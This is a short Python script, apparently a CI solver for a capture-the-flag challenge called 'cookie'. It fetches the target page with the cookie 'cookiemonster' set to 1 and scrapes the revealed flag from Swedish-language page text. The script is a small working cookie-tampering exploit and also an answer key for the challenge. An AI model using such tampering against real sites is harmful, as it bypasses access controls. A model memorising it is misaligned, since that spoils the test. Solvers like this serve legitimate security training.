#!/usr/bin/env python3
# CI solver for cookie: the page reveals the flag when the cookiemonster cookie
# is set to 1 (it defaults to 0).
import re
import sys

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost"
r = requests.get(TARGET.rstrip("/") + "/", cookies={"cookiemonster": "1"}, timeout=30)
m = re.search(r"Flaggan är:\s*([^\s<.]+)", r.text)
if m:
    print(m.group(1))
